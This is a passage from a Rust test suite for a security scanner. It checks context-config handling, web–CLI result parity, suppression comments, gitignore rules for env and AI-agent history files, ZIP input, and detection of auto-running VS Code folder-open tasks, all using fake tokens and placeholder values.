}

#[test]
fn bad_json_is_bad_input() {
    assert!(matches!(
        api::select("{", "[]", ""),
        Err(ApiError::BadInput(_))
    ));
    assert!(matches!(summary("nope"), Err(ApiError::BadInput(_))));
    assert!(matches!(Scanner::new("fr"), Err(ApiError::BadInput(_))));
}

#[test]
fn paste_keeps_only_suppressions_of_its_own_category() {
    // A secret inside pasted SQL, suppressed inline: the Supabase check reports
    // Client exposure only, so the Secrets suppression must not show up either.
    let sql = format!(
        "-- zwei-ignore: secrets.github_pat test token\nselect '{}';\n{}",
        fake_token(),
        read("paste/supabase_vulnerable.sql")
    );
    let report = parse_report(&paste("supabase_sql", &sql, "en").unwrap());
    assert!(
        report
            .findings
            .iter()
            .all(|f| f.category == Category::ClientExposure)
    );
    assert!(
        report
            .suppressed
            .iter()
            .all(|s| s.rule_id.starts_with("client_exposure.")),
        "{:?}",
        report.suppressed
    );
}

const NGINX_WITHOUT_HYBRID: &str =
    "server {\n    listen 443 ssl;\n    ssl_ecdh_curve prime256v1;\n}\n";
const CONTEXT_PRIVATE: &str = "[context]\nrepo_visibility = \"private\"\n";
const CONTEXT_LONG: &str = "[context]\ncrypto_lifetime = \"long\"\n";
const CONTEXT_BOTH: &str = "[context]\nrepo_visibility = \"private\"\ncrypto_lifetime = \"long\"\n";
const CONTEXT_INVALID: &str = "[context]\nrepo_visibility = \"secret\"\n";
const CONTEXT_BROKEN: &str = "[context\nrepo_visibility = \"private\"\n";

#[derive(Debug, Clone, PartialEq, Eq, PartialOrd, Ord)]
struct SeenFinding {
    rule_id: String,
    severity: Severity,
    confidence: Confidence,
    exposure: Exposure,
    assumptions: Vec<String>,
}

#[derive(Debug, Clone, PartialEq, Eq)]
struct Seen {
    findings: Vec<SeenFinding>,
    applied_context: Vec<String>,
}

fn seen(report: &Report) -> Seen {
    let mut findings: Vec<SeenFinding> = report
        .findings
        .iter()
        .map(|f| SeenFinding {
            rule_id: f.rule_id.clone(),
            severity: f.severity,
            confidence: f.confidence,
            exposure: f.exposure,
            assumptions: f.assumptions.clone(),
        })
        .collect();
    findings.sort();
    Seen {
        findings,
        applied_context: report.applied_context.clone(),
    }
}

fn context_files(token: &str) -> Vec<(String, String)> {
    vec![
        (
            "src.ts".to_string(),
            format!("const token = \"{token}\";\n"),
        ),
        ("nginx.conf".to_string(), NGINX_WITHOUT_HYBRID.to_string()),
    ]
}

fn expected_context(config: Option<&[u8]>) -> Result<Context, String> {
    match config {
        None => Ok(Context::default()),
        Some(bytes) => context::parse(bytes).map_err(|e| e.to_string()),
    }
}

fn expected_files_report(
    files: &[(String, String)],
    config: Option<&[u8]>,
) -> Result<Seen, String> {
    let ctx = expected_context(config)?;
    let target = Target::Codebase {
        path: ".".to_string(),
        git_commit: None,
        files_scanned: 0,
        coverage: zwei_core::Coverage::default(),
    };
    let mut report = scan_files(
        files.iter().cloned(),
        target,
        None,
        &opts(Lang::En),
        &mut |_| {},
    )
    .map_err(|e| e.to_string())?;
    context::apply(&mut report, ctx);
    Ok(seen(&report))
}

fn assert_refused(result: Result<String, ApiError>, config: Option<&[u8]>, label: &str) {
    let expected = expected_context(config).expect_err("refused row has context bytes");
    let err = result.expect_err(label);
    assert!(matches!(err, ApiError::BadInput(_)), "{label}: {err:?}");
    assert_eq!(err.code(), "bad_input", "{label}");
    assert!(
        err.to_string().contains(&expected),
        "{label}: {err} does not carry CLI message `{expected}`"
    );
}

#[test]
fn context_rows_match_scan_files_through_add_file_and_add_context() {
    let token = fake_token();
    let rows = [
        ("none", None),
        ("private", Some(CONTEXT_PRIVATE)),
        ("crypto_long", Some(CONTEXT_LONG)),
        ("invalid_visibility", Some(CONTEXT_INVALID)),
        ("broken_toml", Some(CONTEXT_BROKEN)),
    ];
    for (name, config) in rows {
        let base = context_files(&token);
        let mut with_file = base.clone();
        if let Some(text) = config {
            with_file.push(("zwei.toml".to_string(), text.to_string()));
        }

        let expected_file = expected_files_report(&with_file, config.map(str::as_bytes));
        let mut scanner = Scanner::with_clock("en", fixed_clock).expect("scanner");
        for (path, text) in &with_file {
            scanner.add_file(path, text.as_bytes()).expect("add_file");
        }
        let got_file = scanner.finish();
        match expected_file {
            Ok(expected) => assert_eq!(
                seen(&parse_report(&got_file.expect("finish"))),
                expected,
                "{name}: add_file"
            ),
            Err(_) => assert_refused(got_file, config.map(str::as_bytes), name),
        }

        let expected_context_scan = expected_files_report(&base, config.map(str::as_bytes));
        let mut scanner = Scanner::with_clock("en", fixed_clock).expect("scanner");
        for (path, text) in &base {
            scanner.add_file(path, text.as_bytes()).expect("add_file");
        }
        if let Some(text) = config {
            scanner.add_context(text.as_bytes()).expect("add_context");
        }
        let got_context = scanner.finish();
        match expected_context_scan {
            Ok(expected) => assert_eq!(
                seen(&parse_report(&got_context.expect("finish"))),
                expected,
                "{name}: add_context"
            ),
            Err(_) => assert_refused(
                got_context,
                config.map(str::as_bytes),
                &format!("{name}: add_context"),
            ),
        }
    }
}

#[test]
fn only_root_zwei_toml_sets_context() {
    let token = fake_token();
    let mut scanner = Scanner::with_clock("en", fixed_clock).expect("scanner");
    scanner
        .add_file("src.ts", format!("const token = \"{token}\";\n").as_bytes())
        .expect("add_file");
    scanner
        .add_file("sub/zwei.toml", CONTEXT_PRIVATE.as_bytes())
        .expect("add_file");
    let report = parse_report(&scanner.finish().expect("finish"));
    let token_finding = report
        .findings
        .iter()
        .find(|f| f.rule_id == "secrets.github_pat")
        .expect("token finding");
    assert_eq!(token_finding.exposure, Exposure::Internet);
    assert_eq!(token_finding.confidence, Confidence::Medium);
    assert!(
        token_finding
            .assumptions
            .iter()
            .any(|a| a == REPO_IS_PUBLIC)
    );
    assert!(report.applied_context.is_empty());
}

#[test]
fn context_given_twice_is_applied_once() {
    let token = fake_token();
    let mut scanner = Scanner::with_clock("en", fixed_clock).expect("scanner");
    scanner
        .add_file("src.ts", format!("const token = \"{token}\";\n").as_bytes())
        .expect("add_file");
    scanner
        .add_file("nginx.conf", NGINX_WITHOUT_HYBRID.as_bytes())
        .expect("add_file");
    scanner
        .add_file("zwei.toml", CONTEXT_LONG.as_bytes())
        .expect("add_file");
    scanner
        .add_context(CONTEXT_LONG.as_bytes())
        .expect("add_context");
    let report = parse_report(&scanner.finish().expect("finish"));
    let pq = report
        .findings
        .iter()
        .find(|f| f.rule_id == "crypto.pq_tls_groups_without_hybrid")
        .expect("crypto.pq finding");
    assert_eq!(
        pq.severity,
        Severity::Medium,
        "long raises Low to Medium exactly once"
    );
    assert_eq!(report.applied_context, [APPLIED_CRYPTO_LONG.to_string()]);
}

#[test]
fn add_context_does_not_count_as_a_scanned_file() {
    let token = fake_token();
    let mut scanner = Scanner::with_clock("en", fixed_clock).expect("scanner");
    scanner
        .add_file("src.ts", format!("const token = \"{token}\";\n").as_bytes())
        .expect("add_file");
    scanner
        .add_context(CONTEXT_PRIVATE.as_bytes())
        .expect("add_context");
    let report = parse_report(&scanner.finish().expect("finish"));
    match &report.targets[0] {
        Target::Codebase { files_scanned, .. } => assert_eq!(*files_scanned, 1),
        other => panic!("unexpected target {other:?}"),
    }
    let token_finding = report
        .findings
        .iter()
        .find(|f| f.rule_id == "secrets.github_pat")
        .expect("token finding");
    assert_eq!(token_finding.exposure, Exposure::Repo);
    assert_eq!(report.applied_context, [APPLIED_PRIVATE.to_string()]);
}

#[test]
fn add_context_refuses_oversized_and_non_utf8_bytes() {
    assert_eq!(CONTEXT_MAX_BYTES, 64 * 1024);
    let mut over = CONTEXT_PRIVATE.as_bytes().to_vec();
    over.resize(CONTEXT_MAX_BYTES as usize + 1, b'x');
    for bytes in [over, b"[context]\n# \xff\n".to_vec()] {
        let expected = context::parse(&bytes).unwrap_err().to_string();
        let mut scanner = Scanner::with_clock("en", fixed_clock).expect("scanner");
        scanner.add_context(&bytes).expect("add_context");
        let err = scanner.finish().expect_err("refused context");
        assert!(matches!(err, ApiError::BadInput(_)), "{err:?}");
        assert_eq!(err.code(), "bad_input");
        assert!(
            err.to_string().contains(&expected),
            "{err} does not carry `{expected}`"
        );
    }
}

#[test]
fn both_context_keys_match_cli_expected_values() {
    let token = fake_token();
    let mut scanner = Scanner::with_clock("en", fixed_clock).expect("scanner");
    scanner
        .add_file("src.ts", format!("const token = \"{token}\";\n").as_bytes())
        .expect("add_file");
    scanner
        .add_file("nginx.conf", NGINX_WITHOUT_HYBRID.as_bytes())
        .expect("add_file");
    scanner
        .add_file("zwei.toml", CONTEXT_BOTH.as_bytes())
        .expect("add_file");
    let report = parse_report(&scanner.finish().expect("finish"));
    let token_finding = report
        .findings
        .iter()
        .find(|f| f.rule_id == "secrets.github_pat")
        .expect("token finding");
    assert_eq!(token_finding.exposure, Exposure::Repo);
    assert!(
        !token_finding
            .assumptions
            .iter()
            .any(|a| a == REPO_IS_PUBLIC)
    );
    assert_eq!(token_finding.confidence, Confidence::High);
    let pq = report
        .findings
        .iter()
        .find(|f| f.rule_id == "crypto.pq_tls_groups_without_hybrid")
        .expect("crypto.pq finding");
    assert_eq!(pq.severity, Severity::Medium);
    assert_eq!(
        report.applied_context,
        [APPLIED_PRIVATE.to_string(), APPLIED_CRYPTO_LONG.to_string()]
    );
}

include!("fixtures/web_parity_cases.rs");

fn scan_parity_folder(scenario: &parity::ParityScenario) -> Report {
    let listing: Vec<Value> = scenario
        .tree
        .iter()
        .map(|(path, bytes)| json!({ "path": path, "size": bytes.len() }))
        .collect();
    let ignores = parity::ignores_json(&scenario.tree);
    let selected_json = api::select(
        &json!(listing).to_string(),
        &json!(ignores).to_string(),
        &parity::gitmodules(&scenario.tree),
    )
    .expect("select");
    let selected: Value = serde_json::from_str(&selected_json).expect("selection JSON");
    let files: Vec<String> = selected["files"]
        .as_array()
        .expect("files")
        .iter()
        .map(|v| v.as_str().expect("path").to_string())
        .collect();
    let nested_repos: Vec<String> = selected["nested_repos"]
        .as_array()
        .expect("nested_repos")
        .iter()
        .map(|v| v.as_str().expect("path").to_string())
        .collect();
    let left_out: Vec<(String, u64)> = selected["left_out"]
        .as_array()
        .expect("left_out")
        .iter()
        .map(|v| {
            (
                v["path"].as_str().expect("path").to_string(),
                v["size"].as_u64().expect("size"),
            )
        })
        .collect();

    let mut scanner = Scanner::with_clock("en", fixed_clock).expect("scanner");
    for path in &files {
        scanner
            .add_file(path, scenario.bytes(path))
            .expect("add_file");
    }
    for repo in &nested_repos {
        scanner.add_nested_repo(repo).expect("add_nested_repo");
    }
    for (path, size) in &left_out {
        if *size > parity::FILE_LIMIT {
            scanner
                .add_left_out_file(path, *size, &[])
                .expect("add_left_out_file");
        } else {
            scanner
                .add_left_out_file(path, *size, scenario.bytes(path))
                .expect("add_left_out_file");
        }
    }
    parse_report(&scanner.finish().expect("finish"))
}

#[test]
fn folder_scan_matches_the_expected_list_for_all_eleven_repos() {
    for scenario in parity::scenarios() {
        let expected = parity::expected(&scenario);
        if scenario.expect.is_empty() {
            assert!(
                expected.is_empty(),
                "{}: expected no findings: {expected:#?}",
                scenario.name
            );
        }
        for (rule_id, status) in &scenario.expect {
            assert!(
                expected
                    .iter()
                    .any(|f| f.rule_id == *rule_id && f.status == *status),
                "{}: expected {rule_id} {status:?}: {expected:#?}",
                scenario.name
            );
        }
        let report = scan_parity_folder(&scenario);
        assert_eq!(
            parity::findings(&report),
            expected,
            "{}: folder findings",
            scenario.name
        );
        match &report.targets[0] {
            Target::Codebase { files_scanned, .. } => assert_eq!(
                *files_scanned,
                scenario.selected.len(),
                "{}: left-out files and nested repos do not count",
                scenario.name
            ),
            other => panic!("unexpected target {other:?}"),
        }
    }
}

#[test]
fn add_file_keeps_open_command_skips_as_left_out() {
    let long = parity::long_tasks();
    let non_utf8 = [0xff, 0xfe, b'{', b'}'];
    let mut oversized = vec![b' '; parity::FILE_LIMIT as usize + 1];
    oversized[0] = b'{';
    let cases: Vec<(&str, Vec<u8>, zwei_core::Status, &str)> = vec![
        (
            "minified",
            long.into_bytes(),
            zwei_core::Status::Info,
            "folderOpen",
        ),
        (
            "not utf8",
            non_utf8.to_vec(),
            zwei_core::Status::Skipped,
            "not UTF-8",
        ),
        (
            "too large",
            oversized,
            zwei_core::Status::Skipped,
            "too large",
        ),
        (
            "binary",
            b"{\"tasks\":[]}\0".to_vec(),
            zwei_core::Status::Skipped,
            "invalid JSON",
        ),
    ];
    for (name, bytes, status, evidence) in cases {
        let mut scanner = Scanner::with_clock("en", fixed_clock).expect("scanner");
        scanner
            .add_file(".vscode/tasks.json", &bytes)
            .expect("add_file");
        let report = parse_report(&scanner.finish().expect("finish"));
        let found: Vec<&Finding> = report
            .findings
            .iter()
            .filter(|f| f.rule_id == "ai_leak.repo_open_command")
            .collect();
        assert_eq!(found.len(), 1, "{name}: {:#?}", report.findings);
        assert_eq!(found[0].status, status, "{name}: {:#?}", found[0]);
        if name != "minified" {
            assert!(
                found[0].evidence.iter().any(|e| e.contains(evidence)),
                "{name}: {:#?}",
                found[0]
            );
        }
        match &report.targets[0] {
            Target::Codebase { files_scanned, .. } => {
                assert_eq!(*files_scanned, 0, "{name}: left out is not scanned")
            }
            other => panic!("unexpected target {other:?}"),
        }
    }
}

#[test]
fn an_open_command_file_is_never_reported_twice() {
    let tasks = parity::folder_open_tasks();
    let mut scanner = Scanner::with_clock("en", fixed_clock).expect("scanner");
    scanner
        .add_file(".vscode/tasks.json", tasks.as_bytes())
        .expect("add_file");
    scanner
        .add_left_out_file(".vscode/tasks.json", tasks.len() as u64, tasks.as_bytes())
        .expect("add_left_out_file");
    scanner
        .add_left_out_file(".vscode/tasks.json", tasks.len() as u64, tasks.as_bytes())
        .expect("add_left_out_file again");
    let report = parse_report(&scanner.finish().expect("finish"));
    let found: Vec<&Finding> = report
        .findings
        .iter()
        .filter(|f| f.rule_id == "ai_leak.repo_open_command")
        .collect();
    assert_eq!(found.len(), 1, "{:#?}", report.findings);
    assert!(found[0].assumptions.is_empty(), "{:#?}", found[0]);

    let mut scanner = Scanner::with_clock("en", fixed_clock).expect("scanner");
    scanner
        .add_left_out_file(".vscode/tasks.json", tasks.len() as u64, tasks.as_bytes())
        .expect("add_left_out_file");
    scanner
        .add_file(".vscode/tasks.json", tasks.as_bytes())
        .expect("add_file");
    let report = parse_report(&scanner.finish().expect("finish"));
    let found: Vec<&Finding> = report
        .findings
        .iter()
        .filter(|f| f.rule_id == "ai_leak.repo_open_command")
        .collect();
    assert_eq!(found.len(), 1, "{:#?}", report.findings);
    assert!(found[0].assumptions.is_empty(), "{:#?}", found[0]);
}

#[test]
fn suppression_moves_left_out_and_nested_findings_to_suppressed() {
    let tasks = parity::folder_open_tasks();
    let inline = format!("// zwei-ignore: ai_leak.repo_open_command reviewed echo only\n{tasks}");
    let mut scanner = Scanner::with_clock("en", fixed_clock).expect("scanner");
    scanner
        .add_file(
            ".gitignore",
            b".env*\n!.env.example\n.aider*\n.specstory/\n",
        )
        .expect("add_file gitignore");
    scanner
        .add_left_out_file(".vscode/tasks.json", inline.len() as u64, inline.as_bytes())
        .expect("add_left_out_file");
    let report = parse_report(&scanner.finish().expect("finish"));
    assert!(report.findings.is_empty(), "{:#?}", report.findings);
    assert!(
        report
            .suppressed
            .iter()
            .any(|s| s.rule_id == "ai_leak.repo_open_command"),
        "{:#?}",
        report.suppressed
    );

    let mut scanner = Scanner::with_clock("en", fixed_clock).expect("scanner");
    scanner
        .add_file(
            ".gitignore",
            b".env*\n!.env.example\n.aider*\n.specstory/\n",
        )
        .expect("add_file gitignore");
    scanner
        .add_file(".zweiignore", b".vscode/tasks.json\nlib/inner\n")
        .expect("add_file zweiignore");
    scanner
        .add_left_out_file(".vscode/tasks.json", tasks.len() as u64, tasks.as_bytes())
        .expect("add_left_out_file");
    scanner
        .add_nested_repo("lib/inner")
        .expect("add_nested_repo");
    let report = parse_report(&scanner.finish().expect("finish"));
    assert!(report.findings.is_empty(), "{:#?}", report.findings);
    for id in ["ai_leak.repo_open_command", "config.nested_git_repository"] {
        assert!(
            report.suppressed.iter().any(|s| s.rule_id == id),
            "{id} missing: {:#?}",
            report.suppressed
        );
    }
}

#[test]
fn manual_task_and_subfolder_tasks_give_nothing() {
    let manual =
        r#"{"tasks":[{"label":"manual","command":"echo FAKE","runOptions":{"runOn":"manual"}}]}"#;
    let folder_open = parity::folder_open_tasks();
    let mut scanner = Scanner::with_clock("en", fixed_clock).expect("scanner");
    scanner
        .add_file(
            ".gitignore",
            b".env*\n!.env.example\n.aider*\n.specstory/\n",
        )
        .expect("add_file gitignore");
    scanner
        .add_file(".vscode/tasks.json", manual.as_bytes())
        .expect("add_file");
    scanner
        .add_file("sub/.vscode/tasks.json", folder_open.as_bytes())
        .expect("add_file");
    let report = parse_report(&scanner.finish().expect("finish"));
    assert!(
        report
            .findings
            .iter()
            .all(|f| !f.rule_id.starts_with("ai_leak.repo_open")),
        "{:#?}",
        report.findings
    );
}

#[test]
fn add_unreadable_file_uses_the_fixed_reason_without_assumption() {
    let mut scanner = Scanner::with_clock("en", fixed_clock).expect("scanner");
    scanner
        .add_unreadable_file(".vscode/tasks.json")
        .expect("add_unreadable_file");
    let report = parse_report(&scanner.finish().expect("finish"));
    let found: Vec<&Finding> = report
        .findings
        .iter()
        .filter(|f| f.rule_id == "ai_leak.repo_open_command")
        .collect();
    assert_eq!(found.len(), 1, "{:#?}", report.findings);
    assert_eq!(found[0].status, zwei_core::Status::Skipped);
    assert!(
        found[0].evidence.iter().any(|e| e.contains("unreadable")),
        "{:#?}",
        found[0]
    );
    assert!(found[0].assumptions.is_empty(), "{:#?}", found[0]);
    match &report.targets[0] {
        Target::Codebase { files_scanned, .. } => assert_eq!(*files_scanned, 0),
        other => panic!("unexpected target {other:?}"),
    }
}

#[test]
fn compose_file_with_crlf_keeps_the_same_finding_through_add_file() {
    let lf = "services:\n  postgres:\n    image: postgres:16\n    ports:\n      - \"5432:5432\"\n";
    let crlf = lf.replace('\n', "\r\n");
    let scan = |text: &str| {
        let mut scanner = Scanner::with_clock("en", fixed_clock).expect("scanner");
        scanner
            .add_file("docker-compose.yml", text.as_bytes())
            .expect("add_file");
        parse_report(&scanner.finish().expect("finish"))
    };
    let lf_report = scan(lf);
    let crlf_report = scan(&crlf);
    assert_eq!(lf_report.findings, crlf_report.findings);
    assert_eq!(lf_report.suppressed, crlf_report.suppressed);
    let lf_finding = lf_report
        .findings
        .iter()
        .find(|f| f.rule_id == "config.compose_db_port_public")
        .expect("LF compose Finding");
    let crlf_finding = crlf_report
        .findings
        .iter()
        .find(|f| f.rule_id == "config.compose_db_port_public")
        .unwrap_or_else(|| panic!("CRLF compose Finding missing: {:#?}", crlf_report.findings));
    assert_eq!(crlf_finding.severity, Severity::Medium);
    let lf_loc = lf_finding.location.as_ref().expect("location");
    let crlf_loc = crlf_finding.location.as_ref().expect("location");
    assert_eq!(crlf_loc.file, "docker-compose.yml");
    assert_eq!(
        (crlf_loc.line, crlf_loc.column),
        (lf_loc.line, lf_loc.column)
    );
    assert_eq!(crlf_finding.fingerprint, lf_finding.fingerprint);
}

const GITIGNORE_ENV: &str = "ai_leak.gitignore_env";
const GITIGNORE_HISTORY: &str = "ai_leak.gitignore_agent_history";

fn scan_web_files(files: &[(&str, &[u8])]) -> Report {
    let mut scanner = Scanner::with_clock("en", fixed_clock).expect("scanner");
    for (path, bytes) in files {
        scanner.add_file(path, bytes).expect("add_file");
    }
    parse_report(&scanner.finish().expect("finish"))
}

/// The `service` fixtures of Area Code give the same words as the CLI core,
/// in a version 3 Report, and survive a change of language.
#[test]
fn web_report_is_version_3_with_the_same_services_as_the_cli() {
    let dir = Path::new(env!("CARGO_MANIFEST_DIR")).join("../zwei-code/tests/fixtures/service");
    let files: Vec<(String, String)> = [
        ("docker-compose.yml", "docker-compose.yml"),
        ("src/config.ts", "database_urls.txt"),
    ]
    .iter()
    .map(|(path, name)| {
        let text = std::fs::read_to_string(dir.join(name)).expect("read fixture");
        (path.to_string(), text)
    })
    .collect();
    let bytes: Vec<(&str, &[u8])> = files
        .iter()
        .map(|(path, text)| (path.as_str(), text.as_bytes()))
        .collect();
    let web = scan_web_files(&bytes);
    assert_eq!(web.version, 3);
    assert_eq!(web.baseline_hidden, None);

    let target = Target::Codebase {
        path: ".".to_string(),
        git_commit: None,
        files_scanned: 0,
        coverage: zwei_core::Coverage::default(),
    };
    let cli = scan_files(files, target, None, &opts(Lang::En), &mut |_| {}).expect("scan");
    let services = |report: &Report| -> Vec<(String, u32, Option<String>)> {
        report
            .findings
            .iter()
            .filter_map(|f| {
                let line = f.location.as_ref()?.line;
                // Repo-root facts differ between the two inputs.
                (f.category != Category::AiLeak)
                    .then(|| (f.rule_id.clone(), line, f.service.clone()))
            })
            .collect()
    };
    assert_eq!(services(&web), services(&cli));
    let words: std::collections::BTreeSet<&str> = web
        .findings
        .iter()
        .filter_map(|f| f.service.as_deref())
        .collect();
    assert_eq!(
        words.into_iter().collect::<Vec<_>>(),
        [
            "elasticsearch",
            "memcached",
            "mongodb",
            "mysql",
            "ollama",
            "postgres",
            "redis"
        ]
    );

    let json = serde_json::to_string(&web).expect("serialize");
    let id = parse_report(&relabel(&json, "id").expect("relabel"));
    assert_eq!(services(&id), services(&web));

    let pasted = paste("secrets", &read_service_urls(&dir), "en").expect("paste");
    let pasted = parse_report(&pasted);
    assert_eq!(pasted.version, 3);
    assert!(
        pasted
            .findings
            .iter()
            .any(|f| f.service.as_deref() == Some("postgres"))
    );
}

fn read_service_urls(dir: &Path) -> String {
    std::fs::read_to_string(dir.join("database_urls.txt")).expect("read fixture")
}

fn gitignore_rule_findings(report: &Report) -> Vec<&Finding> {
    report
        .findings
        .iter()
        .filter(|f| f.rule_id == GITIGNORE_ENV || f.rule_id == GITIGNORE_HISTORY)
        .collect()
}

#[test]
fn web_input_without_git_or_gitignore_has_no_gitignore_findings() {
    let report = scan_web_files(&[("src/app.js", b"const x = 1;\n")]);
    assert!(
        gitignore_rule_findings(&report).is_empty(),
        "{:#?}",
        report.findings
    );

    let sub = scan_web_files(&[("sub/.gitignore", b"")]);
    assert!(
        gitignore_rule_findings(&sub).is_empty(),
        "{:#?}",
        sub.findings
    );
}

#[test]
fn web_git_file_or_root_gitignore_marks_a_repo() {
    let check = |name: &str, files: &[(&str, &[u8])]| {
        let report = scan_web_files(files);
        let found = gitignore_rule_findings(&report);
        assert_eq!(found.len(), 2, "{name}: {:#?}", report.findings);
        let env = found
            .iter()
            .find(|f| f.rule_id == GITIGNORE_ENV)
            .unwrap_or_else(|| panic!("{name}: env Finding missing"));
        assert_eq!(env.status, zwei_core::Status::Fail, "{name}");
        assert_eq!(env.severity, Severity::Medium, "{name}");
        let history = found
            .iter()
            .find(|f| f.rule_id == GITIGNORE_HISTORY)
            .unwrap_or_else(|| panic!("{name}: history Finding missing"));
        assert_eq!(history.status, zwei_core::Status::Info, "{name}");
        assert_eq!(history.severity, Severity::Medium, "{name}");
    };
    check(
        "git file",
        &[(".git", b"gitdir: /nowhere/.git/worktrees/x\n".as_slice())],
    );
    check("root gitignore", &[(".gitignore", b"".as_slice())]);
}

#[test]
fn web_root_trace_turns_history_into_fail() {
    let cases: [(&str, &[u8], &[u8]); 2] = [
        (
            ".aider.conf.yml",
            b"model: EXAMPLE\n",
            b".env*\n!.env.example\n.specstory/\n",
        ),
        (
            ".specstory/x.md",
            b"# EXAMPLE SpecStory trace\n",
            b".env*\n!.env.example\n.aider*\n",
        ),
    ];
    for (trace_path, trace_bytes, ignore_bytes) in cases {
        let report = scan_web_files(&[(".gitignore", ignore_bytes), (trace_path, trace_bytes)]);
        let found = gitignore_rule_findings(&report);
        assert_eq!(found.len(), 1, "{trace_path}: {:#?}", report.findings);
        assert_eq!(found[0].rule_id, GITIGNORE_HISTORY, "{trace_path}");
        assert_eq!(found[0].status, zwei_core::Status::Fail, "{trace_path}");
        assert_eq!(found[0].severity, Severity::Medium, "{trace_path}");
    }

    let safe = scan_web_files(&[
        (".git", b"gitdir: /nowhere\n"),
        (
            ".gitignore",
            b".env*\n!.env.example\n.aider*\n.specstory/\n",
        ),
        (".aider.conf.yml", b"model: EXAMPLE\n"),
    ]);
    assert!(
        gitignore_rule_findings(&safe).is_empty(),
        "{:#?}",
        safe.findings
    );
}

fn stored_zip(entries: &[(&str, &[u8])]) -> Vec<u8> {
    let mut out = Vec::new();
    let mut central = Vec::new();
    for (name, data) in entries {
        let name = name.as_bytes();
        let crc = zwei_wasm::zip::crc32(data);
        let offset = out.len() as u32;
        let size = data.len() as u32;

        out.extend_from_slice(&0x0403_4b50u32.to_le_bytes());
        out.extend_from_slice(&20u16.to_le_bytes());
        out.extend_from_slice(&0x0800u16.to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes());
        out.extend_from_slice(&crc.to_le_bytes());
        out.extend_from_slice(&size.to_le_bytes());
        out.extend_from_slice(&size.to_le_bytes());
        out.extend_from_slice(&(name.len() as u16).to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes());
        out.extend_from_slice(name);
        out.extend_from_slice(data);

        central.extend_from_slice(&0x0201_4b50u32.to_le_bytes());
        central.extend_from_slice(&20u16.to_le_bytes());
        central.extend_from_slice(&20u16.to_le_bytes());
        central.extend_from_slice(&0x0800u16.to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes());
        central.extend_from_slice(&crc.to_le_bytes());
        central.extend_from_slice(&size.to_le_bytes());
        central.extend_from_slice(&size.to_le_bytes());
        central.extend_from_slice(&(name.len() as u16).to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes());
        central.extend_from_slice(&0u32.to_le_bytes());
        central.extend_from_slice(&offset.to_le_bytes());
        central.extend_from_slice(name);
    }
    let cd_offset = out.len() as u32;
    let cd_size = central.len() as u32;
    out.extend_from_slice(&central);
    out.extend_from_slice(&0x0605_4b50u32.to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes());
    out.extend_from_slice(&(entries.len() as u16).to_le_bytes());
    out.extend_from_slice(&(entries.len() as u16).to_le_bytes());
    out.extend_from_slice(&cd_size.to_le_bytes());
    out.extend_from_slice(&cd_offset.to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes());
    out
}

fn scan_web_with_ignore(ignore: &[u8], add: impl FnOnce(&mut Scanner)) -> Report {
    let mut scanner = Scanner::with_clock("en", fixed_clock).expect("scanner");
    scanner.add_file(".gitignore", ignore).expect("add_file");
    add(&mut scanner);
    parse_report(&scanner.finish().expect("finish"))
}

#[test]
fn web_zip_root_git_folder_counts_as_a_repo() {
    let bytes = stored_zip(&[
        (".git/HEAD", b"ref: refs/heads/main\n".as_slice()),
        ("src/app.js", b"const x = 1;\n".as_slice()),
    ]);
    let mut scanner = Scanner::with_clock("en", fixed_clock).expect("scanner");
    scanner.add_zip(&bytes).expect("add_zip");
    let report = parse_report(&scanner.finish().expect("finish"));
    let found = gitignore_rule_findings(&report);
    assert_eq!(found.len(), 2, "{:#?}", report.findings);
    let env = found
        .iter()
        .find(|f| f.rule_id == GITIGNORE_ENV)
        .unwrap_or_else(|| panic!("env Finding missing: {:#?}", report.findings));
    assert_eq!(env.status, zwei_core::Status::Fail);
    assert_eq!(env.severity, Severity::Medium);
    let history = found
        .iter()
        .find(|f| f.rule_id == GITIGNORE_HISTORY)
        .unwrap_or_else(|| panic!("history Finding missing: {:#?}", report.findings));
    assert_eq!(history.status, zwei_core::Status::Info);
    assert_eq!(history.severity, Severity::Medium);
    match &report.targets[0] {
        Target::Codebase { files_scanned, .. } => {
            assert_eq!(*files_scanned, 1, ".git is never scanned");
        }
        other => panic!("unexpected target {other:?}"),
    }
}

#[test]
fn web_skipped_agent_history_traces_fail_history() {
    const NO_AIDER: &[u8] = b"target/\n.env*\n!.env.example\n.specstory/\n";
    const NO_SPECSTORY: &[u8] = b"target/\n.env*\n!.env.example\n.aider*\n";
    let long = "x".repeat(1001);
    let cases: [(&[u8], &str, &[u8], &str); 3] = [
        (
            NO_AIDER,
            ".aider.chat.history.md",
            long.as_bytes(),
            "long line",
        ),
        (NO_AIDER, ".aider.conf.yml", b"\0\x01binary", "binary"),
        (NO_SPECSTORY, ".specstory/x.md", b"caf\xe9\n", "not UTF-8"),
    ];
    for (ignore, path, bytes, label) in cases {
        let report = scan_web_with_ignore(ignore, |scanner| {
            scanner.add_file(path, bytes).expect("add_file");
        });
        let found = gitignore_rule_findings(&report);
        let history = found
            .iter()
            .find(|f| f.rule_id == GITIGNORE_HISTORY)
            .unwrap_or_else(|| panic!("{label}: history Finding missing: {:#?}", report.findings));
        assert_eq!(
            history.status,
            zwei_core::Status::Fail,
            "{label}: {:#?}",
            report.findings
        );
        assert_eq!(history.severity, Severity::Medium, "{label}");
    }

    let report = scan_web_with_ignore(NO_AIDER, |scanner| {
        scanner
            .add_large_file(".aider.input.history", &[b'x'; 16])
            .expect("add_large_file");
    });
    let found = gitignore_rule_findings(&report);
    let history = found
        .iter()
        .find(|f| f.rule_id == GITIGNORE_HISTORY)
        .unwrap_or_else(|| {
            panic!(
                "over 1 MiB: history Finding missing: {:#?}",
                report.findings
            )
        });
    assert_eq!(history.status, zwei_core::Status::Fail);
    assert_eq!(history.severity, Severity::Medium);
}

#[test]
fn web_zip_skipped_trace_fails_history() {
    let long = "x".repeat(1001);
    let bytes = stored_zip(&[
        (".git/HEAD", b"ref: refs/heads/main\n".as_slice()),
        (
            ".gitignore",
